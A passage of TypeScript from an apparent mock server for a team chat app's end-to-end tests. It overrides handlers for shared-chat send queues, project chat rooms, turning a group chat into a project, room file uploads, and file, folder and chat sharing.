      if (!this.queueSending && this.sharedChats.has(c.params.id!) && others(c.params.id!, c.user.id).length) fail('conflict', 409, '다른 사람의 메시지가 먼저 기다리고 있어요. 그다음에 보낼게요.', undefined, { reason: 'shared_chat_next' })
      return baseSend(c)
    }
    const baseWaiting = this.othersWaiting.bind(this)
    this.othersWaiting = (chatId, viewer) => {
      const n = (baseWaiting(chatId, viewer).waiting ?? 0) + others(chatId, viewer).length
      return n ? { waiting: n } : {}
    }
    const basePublish = this.publish.bind(this)
    this.publish = (ev) => {
      basePublish(ev)
      if (ev.type !== 'message.done' || ev.data.message.role !== 'assistant') return
      const gen = this.generation
      const { chatId, message } = ev.data
      setTimeout(() => { if (gen === this.generation) this.queueAnswerEnded(chatId, message) }, 0)
    }
    // the person's own new turn (an Edit, a Regenerate after a Stop) goes first, and what waits then waits for its answer
    // (docs/decisions/20261129-cancel-sends-queued.md "Unchanged"), not for "Send now"
    const ownTurn = (chatId: string, userId: string) => {
      const q = this.sendQueues.get(`${chatId}:${userId}`)
      if (!q?.items.length || (q.paused !== 'stopped' && q.paused !== 'error')) return
      q.paused = null
      q.error = null
      this.queueChanged(chatId, userId)
    }
    const baseStart = this.startTurn.bind(this)
    this.startTurn = (chatId, user, prompt, parentId) => { const a = baseStart(chatId, user, prompt, parentId); ownTurn(chatId, user.id); return a }
    const baseShared = this.sharedTurn.bind(this)
    this.sharedTurn = (chat, user, prompt, parentId) => { const a = baseShared(chat, user, prompt, parentId); ownTurn(chat.id, user.id); return a }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      baseReset(o)
      this.sendQueues.clear()
    }
    return true
  }

  // ---------------- list folders (server/src/chat/nav-folders.ts) ----------------
  /** my list folders (each person's own; nobody else's is ever listed, counted or changed: 404) */
  navFolders: { id: string; userId: string; kind: 'chats' | 'rooms'; name: string; position: number }[] = []
  /** `${userId}:${chat or room id}` → the folder it is in, for that person */
  navItems = new Map<string, string>()
  readonly navFoldersInstalled = this.installNavFolders()

  // ---------------- a team project's own chat room (server/src/rooms/project-room.ts, short) ----------------
  // POST /api/projects/:id/room makes it the first time (named after the project); its members are the project's readers
  // (sharedAudience), worked out on every read, so adding or removing someone on the project changes the room; each
  // viewer's Room.project (canSave: write on the folder, not a guest) and Project.room. A file sent there lands in the
  // project's Chat attachments folder (the uploads below, PR 2's rule: server/src/uploads/shared-chat.ts); deleting its
  // message leaves the file there. Inside it Add people / Remove / Rename / Leave answer 403 project_room.
  /** project id → its room's id */
  projectRooms = new Map<string, string>()
  /** a room file's team path in a project room (room file id → path) */
  projectRoomFiles = new Map<string, string>()
  /** files kept in a converted room's storage ("Only in this conversation") */
  roomOnlyFiles = new Set<string>()
  /** POST /__test/make-project: file names that stay, guests who block, and a held move */
  makeProjectStay = new Set<string>()
  makeProjectBlocked = new Set<string>()
  makeProjectHold = false
  makeProjectHeld: (() => void) | null = null
  readonly projectRoomsInstalled = this.installProjectRooms()
  /** the project of a project room */
  projectOfRoom(roomId: string): Project | null {
    for (const [pid, rid] of this.projectRooms) if (rid === roomId) return this.projects.find((p) => p.id === pid) ?? null
    return null
  }
  /** a project room as `u` sees it, or null when they are not one of its people (or its project is in the trash) */
  projectRoomFor(base: Room, u: User): Room | null {
    const p = this.projectOfRoom(base.id)
    if (!p) return base
    const people = this.sharedAudience(p)
    if (!people.some((x) => x.id === u.id)) return null
    return Room.parse({ ...base, name: p.name, canRename: false, managerId: null, memberCount: people.length, peers: people.filter((x) => x.id !== u.id).slice(0, 4).map((x) => ({ id: x.id, name: x.name })),
      projectRoom: true,
      project: { id: p.id, name: p.name, folderPath: p.folderPath, canSave: u.role !== 'guest' && this.access(p.folderPath, u) === 'write', room: true,
        attach: this.access(p.folderPath, u) !== 'write' ? 'read_only' : this.access(`${p.folderPath}/${CHAT_FILES_FOLDER[this.settings.defaultLocale as Locale] ?? CHAT_FILES_FOLDER.en}`, u) === 'write' ? 'ok' : 'folder',
        leave: people.length > 1 ? 'yes' : 'last' } })
  }
  private installProjectRooms() {
    const h = this.handlers
    const over = (name: ApiName, fn: (c: Ctx, base: Handler) => unknown) => {
      const base = h[name]!
      h[name] = (c) => fn(c, base)
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      this.projectRooms = new Map()
      this.projectRoomFiles = new Map()
      this.roomOnlyFiles = new Set()
      this.makeProjectStay = new Set()
      this.makeProjectBlocked = new Set()
      this.makeProjectHold = false
      this.makeProjectHeld = null
      return baseReset(o)
    }
    const roomOf = (c: Ctx) => {
      const r = this.rooms.find((x) => x.id === c.params.id)
      const mine = r && this.projectRoomFor(r, c.user)
      return mine ?? fail('not_found', 404)
    }
    // what these four were before this layer
    const previous = { uploadRoomFile: h.uploadRoomFile, sendRoomMessage: h.sendRoomMessage, deleteRoomMessage: h.deleteRoomMessage, roomFile: h.roomFile }
    const inProjectRoom = (c: Ctx) => { if (this.projectOfRoom(c.params.id)) fail('forbidden', 403, undefined, undefined, { reason: 'project_room' }) }
    h.openProjectRoom = (c) => {
      const p = this.projects.find((x) => x.id === c.params.id && !x.inTrash)
      if (!p || !this.projectSees(p, c.user)) fail('not_found', 404)
      const segs = p!.folderPath.split('/')
      if (segs.length !== 2 || segs[0] !== 'projects') fail('conflict', 409, undefined, undefined, { reason: 'project_not_linkable' })
      let id = this.projectRooms.get(p!.id)
      if (!id) {
        id = uuidv7()
        this.projectRooms.set(p!.id, id)
        this.rooms.push(Room.parse({ id, kind: 'group', name: p!.name, canRename: false, managerId: null, groupId: null, memberCount: 0, peers: [], lastSeq: 0, unreadCount: 0, threadsUnread: 0, nextThreadId: null, mentioned: false, lastReadSeq: 0, lastMessage: null, muted: false, notify: { own: null, byDefault: 'mentions', level: 'mentions' }, createdAt: now(), activityAt: now() }))
      }
      // ?listed=1 (opened on purpose: "New project with", Create a channel's Make it a project): listed from the start
      if (c.query.listed === '1') this.rooms = this.rooms.map((r) => (r.id === id ? { ...r, listed: true } : r))
      return this.projectRoomFor(this.rooms.find((r) => r.id === id)!, c.user)
    }
    over('listRooms', (c, base) => {
      const r = base(c) as { items: Room[] }
      return { ...r, items: r.items.flatMap((x) => this.projectRoomFor(x, c.user) ?? []) }
    })
    over('getRoom', (c, base) => this.projectRoomFor(base(c) as Room, c.user) ?? fail('not_found', 404))
    over('listRoomMembers', (c, base) => {
      const p = this.projectOfRoom(c.params.id)
      if (!p) return base(c)
      const r = roomOf(c)
      return { items: this.sharedAudience(p).map((u) => ({ user: { id: u.id, name: u.name }, joinedAt: r.createdAt })) }
    })
    // a project room's files as the server shows them now (rooms/file-refs.ts): in the team folder where they are, or
    // "deleted" while not there (in the trash; a restore brings them back)
    const fileNow = (f: RoomFile, u: User): RoomFile => {
      const path = this.projectRoomFiles.get(f.id)
      if (!path) return this.roomOnlyFiles.has(f.id) ? { ...f, roomOnly: true } : f
      if (!this.files.has(path)) return { ...f, name: '', size: 0, teamFile: true, state: 'deleted' }
      return this.access(path, u) === 'none' ? { ...f, name: '', size: 0, teamFile: true, state: 'unavailable' } : { ...f, teamFile: true, teamPath: path }
    }
    // a department's team room with a folder (docs/decisions/20261121-department-room-files.md): its uploads go to the
    // group folder's Chat attachments, as a project room's go to the project's (server/src/rooms/files.ts teamPlaceFor)
    const groupFolderOf = (roomId: string) => { const r = this.rooms.find((x) => x.id === roomId); return r?.kind === 'team' && r.groupFolder ? r.groupFolder : null }
    over('listRoomMessages', (c, base) => {
      if (!this.projectOfRoom(c.params.id) && !groupFolderOf(c.params.id)) return base(c)
      roomOf(c)
      const r = base(c) as { items: RoomMessage[] }
      return { ...r, items: r.items.map((m) => ({ ...m, files: m.files.map((f) => fileNow(f, c.user)) })) }
    })
    over('getProject', (c, base) => {
      const p = base(c) as Project
      const id = this.projectRooms.get(p.id)
      const r = id ? this.rooms.find((x) => x.id === id) : null
      return r && p.member !== false && !p.inTrash ? { ...p, room: { id: r.id, unread: 0 } } : p
    })
    over('listProjects', (c, base) => {
      const out = base(c) as { items: Project[] }
      return { ...out, items: out.items.map((p) => { const id = this.projectRooms.get(p.id); return id && p.member !== false && !p.inTrash ? { ...p, room: { id, unread: 0 } } : p }) }
    })
    const sentFiles = new Map<string, RoomFile>()
    // a plain room's file's bytes (kept with the room: GET /api/rooms/:id/files/:fileId reads them)
    const sentBytes = new Map<string, { data: Uint8Array; mime: string }>()
    // a file sent in a project room: into the project's Chat attachments folder (a read-only person: 403)
    h.uploadRoomFile = async (c) => {
      const r = roomOf(c)
      const p = this.projectOfRoom(r.id)
      const data = new Uint8Array(await c.file!.arrayBuffer())
      const name = c.body.name ?? c.file!.name
      const id = uuidv7()
      const group = p ? null : groupFolderOf(r.id)
      // a department's room: into the group folder's Chat attachments, unless the file is one a test keeps in the room
      // (POST /__test/make-project {stay}: a wider folder rule, a narrowed Chat attachments, a read-only uploader), which
      // stays in room storage, "Only in this conversation"
      if (group) {
        if (this.makeProjectStay.has(name)) {
          this.roomOnlyFiles.add(id)
          r.roomFiles = true
          const base = this.rooms.find((x) => x.id === r.id)
          if (base) base.roomFiles = true
        } else {
          const folder = `${group}/${CHAT_FILES_FOLDER[this.settings.defaultLocale as Locale] ?? CHAT_FILES_FOLDER.en}`
          if (!this.files.has(folder)) this.files.set(folder, { type: 'folder', mtime: now() })
          const dot = name.lastIndexOf('.')
          let path = `${folder}/${name}`
          for (let n = 2; this.files.has(path); n++) path = `${folder}/${dot > 0 ? `${name.slice(0, dot)} (${n})${name.slice(dot)}` : `${name} (${n})`}`
          this.putFile(path, data)
          this.projectRoomFiles.set(id, path)
        }
      }
      if (p) {
        const folder = `${p.folderPath}/${CHAT_FILES_FOLDER[this.settings.defaultLocale as Locale] ?? CHAT_FILES_FOLDER.en}`
        if (this.access(folder, c.user) !== 'write') fail('forbidden', 403, undefined, undefined, { reason: 'shared_upload_read_only' })
        if (!this.files.has(folder)) this.files.set(folder, { type: 'folder', mtime: now() })
        const dot = name.lastIndexOf('.')
        let path = `${folder}/${name}`
        for (let n = 2; this.files.has(path); n++) path = `${folder}/${dot > 0 ? `${name.slice(0, dot)} (${n})${name.slice(dot)}` : `${name} (${n})`}`
        this.putFile(path, data)
        this.projectRoomFiles.set(id, path)
      }
      const mime = c.file!.type || mimeOf(name) || 'application/octet-stream'
      const file: RoomFile = { id, name, size: data.byteLength, mime, kind: mime.startsWith('image/') ? 'image' : 'document', thumb: false }
      sentFiles.set(id, file)
      if (!p && !this.projectRoomFiles.has(id)) sentBytes.set(id, { data, mime })
      return { status: 201, body: file }
    }
    h.sendRoomMessage = (c) => {
      const room = this.rooms.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!this.projectRoomFor(room, c.user)) fail('not_found', 404)
      const list = this.roomMessages.get(room.id) ?? []
      const seq = Math.max(room.lastSeq, 0, ...list.map((x) => x.seq)) + 1
      const files = (c.body.fileIds as string[]).map((id) => sentFiles.get(id) ?? fail('validation', 400))
      const message = RoomMessage.parse({ id: uuidv7(), roomId: room.id, seq, authorKind: 'user', author: { id: c.user.id, name: c.user.name }, askedBy: null, visibility: 'room', body: c.body.body, replyTo: null, mentions: c.body.mentions ?? [], files, createdAt: now(), editedAt: null, deletedAt: null, ...(c.body.threadRootId ? { threadRootId: c.body.threadRootId } : {}) })
      list.push(message)
      this.roomMessages.set(room.id, list)
      Object.assign(room, { lastSeq: seq, lastReadSeq: seq, activityAt: message.createdAt, lastMessage: { id: message.id, seq, author: message.author, excerpt: message.body.slice(0, 120), fileCount: files.length, deleted: false, createdAt: message.createdAt } })
      this.publish({ type: 'room.message', data: { roomId: room.id, message: { ...message, files: message.files.map((f) => fileNow(f, c.user)) } } })
      return { status: 201, body: { ...message, files: message.files.map((f) => fileNow(f, c.user)) } }
    }
    // the message goes for everyone; in a project room its files stay in Chat attachments (D3)
    h.deleteRoomMessage = (c) => {
      const room = this.rooms.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const list = this.roomMessages.get(room.id) ?? []
      const m = list.find((x) => x.id === c.params.messageId && x.author?.id === c.user.id) ?? fail('not_found', 404)
      const gone = RoomMessage.parse({ ...m, body: '', files: [], deletedAt: now() })
      this.roomMessages.set(room.id, list.map((x) => (x.id === m.id ? gone : x)))
      this.publish({ type: 'room.message', data: { roomId: room.id, message: gone } })
      return { status: 204, body: null }
    }
    h.roomFile = (c) => {
      const kept = sentBytes.get(c.params.fileId)
      if (kept) return new Response(kept.data as unknown as BodyInit, { headers: { 'content-type': kept.mime } })
      const path = this.projectRoomFiles.get(c.params.fileId)
      const n = path ? this.files.get(path) : undefined
      if (!n || n.type !== 'file') fail('not_found', 404)
      return new Response(n!.data! as unknown as BodyInit, { headers: { 'content-type': mimeOf(path!) ?? 'application/octet-stream' } })
    }
    // ---- "Make it a project" (POST /api/rooms/:id/make-project, short: server/src/rooms/make-project.ts) ----
    // A group chat of mine (not a project's room) becomes a team project: its members are the project's people, the room
    // is renamed and becomes the project's chat room, and its files move to the project's Chat attachments (at once, or
    // held until POST /__test/make-project {release: true} when {hold: true} was set: Room.filesMoving meanwhile). A file
    // whose name is in {stay: [...]} stays in the room (RoomFile.roomOnly; the room's Files list then lists it:
    // Room.roomFiles). {blocked: [userId]}: those members are guests in another place (409 guest_one_place).
    // The members hash is the sorted member ids: a change of the room's peers since the read answers 409 members_changed.
    const membersOf = (r: Room, u: User) => [{ id: u.id, name: u.name }, ...r.peers]
    const hashOf = (ids: { id: string }[]) => ids.map((x) => x.id).sort().join(',')
    const convertible = (c: Ctx) => {
      if (c.user.role === 'guest') fail('not_found', 404)
      const r = this.rooms.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (r!.kind !== 'group' || this.projectOfRoom(r!.id)) fail('conflict', 409, undefined, undefined, { reason: 'not_convertible' })
      return r!
    }
    const folderFor = (name: string) => {
      let n = name
      for (let i = 2; this.files.has(`projects/${n}`) || this.projects.some((x) => x.folderPath === `projects/${n}`); i++) n = `${name}-${i}`
      return n
    }
    const badName = (name: string) => (!name.trim() ? 'Enter a name.' : name.length > 100 ? 'The name is too long.' : /^(claude|agents|gemini|skill)\.md$/i.test(name.trim()) ? 'A project can’t have this name.' : undefined)
    const roomFilesOf = (roomId: string) => (this.roomMessages.get(roomId) ?? []).filter((m) => !m.deletedAt && !m.event && m.visibility === 'room').flatMap((m) => m.files)
    const finishMove = (r: Room, p: Project, actorId: string) => {
      const folder = `${p.folderPath}/${CHAT_FILES_FOLDER[this.settings.defaultLocale as Locale] ?? CHAT_FILES_FOLDER.en}`
      if (!this.files.has(folder)) this.files.set(folder, { type: 'folder', mtime: now() })
      let moved = 0, kept = 0
      for (const f of roomFilesOf(r.id)) {
        const bytes = sentBytes.get(f.id)
        if (this.makeProjectStay.has(f.name) || !bytes) { kept++; this.roomOnlyFiles.add(f.id); continue }
        const dot = f.name.lastIndexOf('.')
        let path = `${folder}/${f.name}`
        for (let n = 2; this.files.has(path); n++) path = `${folder}/${dot > 0 ? `${f.name.slice(0, dot)} (${n})${f.name.slice(dot)}` : `${f.name} (${n})`}`
        this.putFile(path, bytes.data)
        this.projectRoomFiles.set(f.id, path)
        sentBytes.delete(f.id)
        moved++
      }
      delete r.filesMoving
      if (kept) r.roomFiles = true
      else delete r.roomFiles
      const list = this.roomMessages.get(r.id) ?? []
      const seq = Math.max(r.lastSeq, 0, ...list.map((x) => x.seq)) + 1
      const line = RoomMessage.parse({ id: uuidv7(), roomId: r.id, seq, authorKind: 'user', author: null, askedBy: null, visibility: 'room', body: '', replyTo: null, mentions: [], files: [], createdAt: now(), editedAt: null, deletedAt: null, event: { type: 'project_files_moved', project: { id: p.id, name: p.name }, moved, kept } })
      list.push(line)
      this.roomMessages.set(r.id, list)
      Object.assign(r, { lastSeq: seq })
      this.publish({ type: 'room.message', data: { roomId: r.id, message: line } })
      const actor = this.users.find((u) => u.id === actorId)
      if (actor) this.publish({ type: 'room.updated', data: { roomId: r.id, change: 'updated', room: this.projectRoomFor(r, actor) } })
    }
    h.makeProjectInfo = (c) => {
      const r = convertible(c)
      const members = membersOf(r, c.user)
      const suggestedName = r.name ?? r.peers.map((x) => x.name).join(', ')
      const name = String(c.query.name ?? suggestedName).normalize('NFC').trim()
      const folderName = folderFor(name)
      const files = roomFilesOf(r.id)
      const staying = files.filter((f) => this.makeProjectStay.has(f.name) || !sentBytes.has(f.id)).length
      const nameError = badName(name)
      return { suggestedName, members, guestsBlocked: members.filter((m) => this.makeProjectBlocked.has(m.id)), filesMoving: files.length - staying, filesStaying: staying, membersHash: hashOf(members), folderName, nameTaken: folderName !== name, ...(nameError ? { nameError } : {}) }
    }
    h.makeProject = (c) => {
      const r = convertible(c)
      if (c.user.role === 'member' && this.settings.projectCreators === 'admins') fail('forbidden', 403, undefined, undefined, { reason: 'projects_admins_only' })
      const members = membersOf(r, c.user)
      if (hashOf(members) !== c.body.membersHash) fail('conflict', 409, 'The people in this conversation changed.', undefined, { reason: 'members_changed' })
      const guest = members.find((m) => this.makeProjectBlocked.has(m.id))
      if (guest) fail('conflict', 409, undefined, undefined, { reason: 'guest_one_place', guestId: guest.id })
      const name = String(c.body.name).normalize('NFC').trim()
      const bad = badName(name)
      if (bad) fail('validation', 400, bad)
      const folderPath = `projects/${folderFor(name)}`
      for (const d of ['projects', folderPath]) if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() })
      this.projectMembers.set(folderPath, { creator: c.user.id, participants: r.peers.map((x) => ({ subjectType: 'user' as const, subjectId: x.id })), version: 1 })
      const p: Project = { id: uuidv7(), name, folderPath, instructions: '', createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), canEdit: true }
      this.projects.push(p)
      this.projectRooms.set(p.id, r.id)
      r.name = name
      const list = this.roomMessages.get(r.id) ?? []
      const seq = Math.max(r.lastSeq, 0, ...list.map((x) => x.seq)) + 1
      const line = RoomMessage.parse({ id: uuidv7(), roomId: r.id, seq, authorKind: 'user', author: { id: c.user.id, name: c.user.name }, askedBy: null, visibility: 'room', body: '', replyTo: null, mentions: [], files: [], createdAt: now(), editedAt: null, deletedAt: null, event: { type: 'project_made', project: { id: p.id, name } } })
      list.push(line)
      this.roomMessages.set(r.id, list)
      Object.assign(r, { lastSeq: seq, lastReadSeq: seq, activityAt: line.createdAt, lastMessage: { id: line.id, seq, author: line.author, excerpt: '', fileCount: 0, deleted: false, createdAt: line.createdAt } })
      this.publish({ type: 'room.message', data: { roomId: r.id, message: line } })
      if (this.makeProjectHold) {
        r.filesMoving = true
        this.makeProjectHeld = () => finishMove(r, p, c.user.id)
      } else finishMove(r, p, c.user.id)
      return { status: 201, body: { project: this.sharedProjectOut(p, c.user), room: this.projectRoomFor(r, c.user) } }
    }
    // a project room's Files list: only the files kept in the room (Room.roomFiles), each roomOnly; none: 404
    const baseList = h.listRoomFiles!
    h.listRoomFiles = (c) => {
      if (!this.projectOfRoom(c.params.id) && !groupFolderOf(c.params.id)) return baseList(c)
      const r = roomOf(c)
      if (!r.roomFiles) fail('not_found', 404)
      const all = (this.roomMessages.get(r.id) ?? []).filter((m) => !m.deletedAt && !m.event && m.visibility === 'room').flatMap((m) => m.files.filter((f) => this.roomOnlyFiles.has(f.id)).map((file) => ({ m, file: { ...file, roomOnly: true as const } })))
      return { items: all.map(({ m, file }) => ({ file, messageId: m.id, roomId: m.roomId, threadRootId: m.threadRootId ?? null, author: m.author, createdAt: m.createdAt })), nextCursor: null }
    }
    // the four above answer project rooms; any other room falls through to what was there, and where there was nothing
    // they answer it too (a plain room's file is kept with the room: the room Files list spec sends and opens them;
    // most specs answer rooms through page.route, which never reaches here)
    for (const name of ['uploadRoomFile', 'sendRoomMessage', 'deleteRoomMessage', 'roomFile'] as const) {
      const mine = h[name]!
      const before = previous[name]
      h[name] = (c) => (this.projectOfRoom(c.params.id) ? mine(c) : before ? before(c) : mine(c))
    }
    for (const name of ['inviteRoomMembers', 'removeRoomMember', 'leaveRoom'] as const) {
      const base = h[name]
      h[name] = (c) => { inProjectRoom(c); return base ? base(c) : fail('not_found', 404) }
    }
  }

  // ---------------- chats shared with people and groups (server/src/chat/people-share.ts, short) ----------------
  // A chat outside projects its creator shares with chosen people and groups: it rides on the shared chats' layer above
  // (sharedChats with no project, so turns, authors and the 404 of everyone else work as there), with who it is shared
  // with here. Test-only: POST /__test/chat-share {confirm?: {memoryAnswers?, fileAnswers?, accountAnswers?, places?,
  // roomsUnseen?, unchecked?, earlierFiles?} | null (what the preview and a save's check say for adds that bring in new
  // people until the next reset; a save of new people needs the key "ok:<the picks>", the preview's), fail?: n (the
  // next n saves answer 500), previewFail?: n (the next n previews answer 503)}. A saved add leaves a "chat.shared" notice for each person who starts to see it.
  peopleShared = new Map<string, { subjects: { subjectType: 'user' | 'group'; subjectId: string }[]; room?: string }>()
  /** `${userId}:${chatId}`: hidden from that person's lists ("Hide from my list") */
  peopleHidden = new Set<string>()
  /** who was one of a chat's people (chat_audience_past): their link says "no longer shared with you" (QA TC-2009) */
  peoplePast = new Map<string, Set<string>>()
  peopleConfirm: { memoryAnswers?: number; fileAnswers?: number; accountAnswers?: number; places?: AnswerSharePlace[]; roomsUnseen?: boolean; unchecked?: number; earlierFiles?: number } | null = null
  peopleFail = 0
  peoplePreviewFail = 0
  /** POST /__test/chat-share {filesNotCopied}: the next first share says this many earlier files could not go with it */
  peopleNotCopied = 0
  readonly peopleSharedInstalled = this.installPeopleShared()

  /** everyone who sees a people-shared chat now: its creator, the active people listed and the active members of the
   * groups listed */
  peopleAudience(chatId: string): string[] {
    const ps = this.peopleShared.get(chatId)
    const s = this.sharedChats.get(chatId)
    if (!ps || !s) return []
    // its creator too, while their account is on (server/src/chat/chat-audience.ts peopleAudience)
    const out = new Set(this.users.some((u) => u.id === s.by.id && u.status === 'active') ? [s.by.id] : [])
    for (const x of ps.subjects) {
      if (x.subjectType === 'user') { if (this.users.some((u) => u.id === x.subjectId && u.status === 'active')) out.add(x.subjectId) }
      else for (const id of this.groups.find((g) => g.id === x.subjectId)?.memberIds ?? []) if (this.users.some((u) => u.id === id && u.status === 'active')) out.add(id)
    }
    // a side chat shared with its room (docs/decisions/20261202-side-chat-share-room.md): the room's people, never a guest
    if (ps.room) for (const id of this.sideRoomPeople(ps.room) ?? []) out.add(id)
    return [...out]
  }

  /** the people of a room (its manager and peers here), active and not guests; null: no such room */
  sideRoomPeople(roomId: string): string[] | null {
    const room = this.rooms.find((r) => r.id === roomId)
    if (!room) return null
    return [...new Set([...(room.managerId ? [room.managerId] : []), ...room.peers.map((p) => p.id)])].filter((id) => this.users.some((u) => u.id === id && u.status === 'active' && !(u as { guest?: boolean }).guest))
  }

  // ---------------- a member shares their own file (server/src/files/shares.ts, short; QA TC-3093) ----------------
  // A file gets a /f/<id> link on first share or Copy link; it opens for whoever the folder rules let in and for the
  // people and groups added (view only); everyone else gets "Ask for access", which the file's owner answers in Activity.
  // The owner: users/<id>/… is that person's, a team file the person in `fileCreators` (none: the team owner and admins
  // share it). Test-only: POST /__test/file-shares {} puts the fixtures in place (Olga's users/olga/notes.md shared with
  // Bob at FILE_LINK_OPEN, users/olga/draft.md shared with nobody, Bob's secret/budget.md that Olga cannot open at
  // FILE_LINK_ASK, a pending request from Bob on Olga's users/olga/report.md, and an Activity row of each other kind);
  // {off: true}: members' sharing off; {limit: n}: the n+1th request answers 429.
  fileLinks = new Map<string, string>()
  fileGrants = new Map<string, { subjectType: 'user' | 'group'; subjectId: string; /** an artifact's file only (migration 372) */ edit?: boolean }[]>()
  fileCreators = new Map<string, string>()
  /** who added each grant and when ("<path>\u0000<type>:<id>"), for Shared with me's "who · when" */
  fileGrantMeta = new Map<string, { by: string; at: string }>()
  fileRequests: { id: string; linkId: string; path: string; userId: string; ownerId: string | null; note: string | null; at: string; state: 'pending' | 'approved' | 'declined' | 'closed' }[] = []
  fileRequestLimit = Infinity
  /** the offers of "nextstep …" answers (Step.fixes): who may run each, and the answer it is on */
  stepFixes = new Map<string, { userId: string; messageId: string; left: number }>()
  lastRemoveFileLinks: boolean | null = null
  /** who ran a share step ("<messageId>:<stepId>"): its record (Step.shared) is theirs alone (chat/store.ts viewSteps) */
  sharedBy = new Map<string, string>()
  readonly fileSharesInstalled = this.installFileShares()

  // ---------------- a member shares a folder in their own files (server/src/files/folder-shares.ts, short) ----------------
  // Docs: docs/decisions/20261116-folder-share-server.md; the web part docs/AGENTS/plan/20261116-1330-folder-share-web.md.
  // A folder at users/<me>/<name>/… (never the personal folder itself or a kept place) gets the file's row: a link id in
  // fileLinks and its people in fileGrants, by the folder's path. Whatever is inside opens by the link and a path inside
  // it (sub) for the people on it, view only; nested shares add up; a paused share opens for nobody until its owner
  // resumes it. A removal answers an undo id (10 minutes, the remover only, once). Test-only: POST /__test/folder-shares
  // {world?: Bob's folders (users/bob/Work with Plan.md, Budget.csv,
  // Q4/Notes.md and a hidden file; users/bob/Drafts; users/bob/downloads), paused?: [path] (the folder on the server is not
  // the one shared; the owner gets the notice), blocked?: {path: reason} (disk, run_active, project), wide?: the
  // caller has Always allow on for wider saves, undoExpired?: every undo has expired}.
  /** shared folders whose folder on the server is not the one shared: nobody opens them until the owner resumes */
  folderPaused = new Set<string>()
  folderBlocks = new Map<string, FolderShareBlock>()
  folderWideSaves = false
  shareUndos = new Map<string, { userId: string; path: string; grants: { subjectType: 'user' | 'group'; subjectId: string }[]; until: number; used: boolean }>()
  readonly folderSharesInstalled = this.installFolderShares()
  // ---------------- Ask for access on a chat's or project's link (server/src/chat/access-requests.ts, short) ----------
  // GET /api/link-access/:kind/:id says open / no_access (canAsk, askedAt) / unknown and nothing of the chat or
  // project; the ask goes to a chat's creator (a chat outside projects; a shared chat of a team project asks for its
  // project), or a team project's creator (none active: the owner and admins). Share goes through the dialogs' own
  // saves here too (putChatAudience, with its confirm; putProjectParticipants); Decline says nothing. Never for guests.
  accessRequests: { id: string; kind: 'chat' | 'project'; targetId: string; userId: string; note: string | null; at: string; state: 'pending' | 'approved' | 'declined' | 'closed'; file?: { path: string; name: string } }[] = []
  readonly accessRequestsInstalled = this.installAccessRequests()
  // named app links (server/src/link-names/resolve.ts): each link named by asking the page's own mock answer as the
  // caller (getChat, getProject without manage, getRoom, sharedFile open, tree for a folder, the file's own access); no
  // access and not there both name nothing
  readonly linkNamesInstalled = this.installLinkNames()
  // ---------------- "Share the files from this chat too?" (docs/decisions/20261121-share-chat-files.md, short) ----------
  // POST /__test/chat-made {chatId, files: [{path, content}], link?} records files a chat made in its creator's own folder
  // (written to the tree; `link`: the answer links them). The creator's check and audience list the ones not in the chat
  // yet with a key over them and their content; a save with withFiles copies them into the chat as chat files on its
  // answer (origin 'shared-copy', from); {chatId, change: path} rewrites one (the press then asks again). The panel's
  // file-access answers ask / asked / copy / no; an ask goes to the creator's Activity and [Add to the chat] copies it.
  chatMade = new Map<string, { answerId: string; files: { path: string; v: number }[] }>()
  readonly shareChatFilesInstalled = this.installShareChatFiles()
  // ---------------- a chat's file edited in place, with versions (server chat/chat-file-edit.ts over ChatFiles P4) ----------
  // A chain per chat file id (the root's: messages and links carry it), version 1 its first bytes. GET …/versions lists
  // them (oldest first, the newest `head`) with canEdit (a text name of a chat shared with people, not one marked a
  // project chat); PUT …/content and POST …/versions/:n/restore add a new head and send every message that carries it
  // again (message.attachments: its tiles' "Updated by"); ?version=n reads an earlier one. Test-only:
  // POST /__test/chat-file-hidden {fileId, from} (carried only by answers hidden from that person: 404 and left out of
  // their messages, as the server's root-carrier rule); POST /__test/chat-file-project {chatId} (a project chat now:
  // its chat files are read-only); POST /__test/chat-file-version {chatId, fileId, content, by, ai?} (someone else's or
  // the AI's save).
  chatFileChains = new Map<string, { id: string; version: number; data: Uint8Array; by: string; byName: string; at: string; ai?: true }[]>()
  chatFileHidden = new Map<string, Set<string>>()
  chatFileProject = new Set<string>()
  readonly chatFileVersionsInstalled = this.installChatFileVersions()
  /** last, over every layer's GET /api/chats/:id: a shared chat with my notice level and where it comes from (mine once
   * I chose one, else the chat's kind; server/src/chat/message-notices.ts) */
  readonly notifyLevelsInstalled = (() => {
    const h = this.handlers
    // every chat in an answer (one chat, a page, the Trina list's groups): a shared one with my level
    const walk = (x: unknown, uid: string): unknown => {
      if (Array.isArray(x)) return x.map((y) => walk(y, uid))
      if (!x || typeof x !== 'object') return x
      const o = x as Record<string, unknown>
      if (typeof o.runState === 'string' && o.shared) return this.withLevel({ type: 'chat.updated', data: { chat: o as unknown as Chat } }, uid).data.chat
      return Object.fromEntries(Object.entries(o).map(([k, v]) => [k, walk(v, uid)]))
    }
    for (const name of ['getChat', 'listChats', 'listChatGroups'] as const) {
      const base = h[name]!
      h[name] = (c) => {
        const out = base(c)
        return out instanceof Promise ? out.then((x) => walk(x, c.user.id)) : walk(out, c.user.id)
      }
    }
    return true
  })()
  private installChatFileVersions() {
    const h = this.handlers
    const TEXT = /\.(md|markdown|txt|csv|html?|json)$/i
    const isKept = (chatId: string) => this.peopleChats.has(chatId) || this.peopleShared.has(chatId)
    const carriers = (fileId: string) => this.messages.filter((m) => m.attachments.some((a) => a.id === fileId))
    const chainOf = (chatId: string, fileId: string, userId: string) => {
      const a = this.attachments.get(fileId)
      if (!a || a.source !== 'chat' || !isKept(chatId) || this.chatFileHidden.get(fileId)?.has(userId)) return fail('not_found', 404)
      let chain = this.chatFileChains.get(fileId)
      if (!chain) {
        const first = carriers(fileId)[0]
        const by = first?.author ?? this.users.find((u) => u.id === (this.sharedChats.get(chatId)?.by.id ?? this.chatOwners.get(chatId))) ?? null
        chain = [{ id: fileId, version: 1, data: a!.data as Uint8Array, by: by?.id ?? 'olga', byName: by?.name ?? 'Olga', at: first?.createdAt ?? now() }]
        this.chatFileChains.set(fileId, chain)
      }
      return { a: a!, chain }
    }
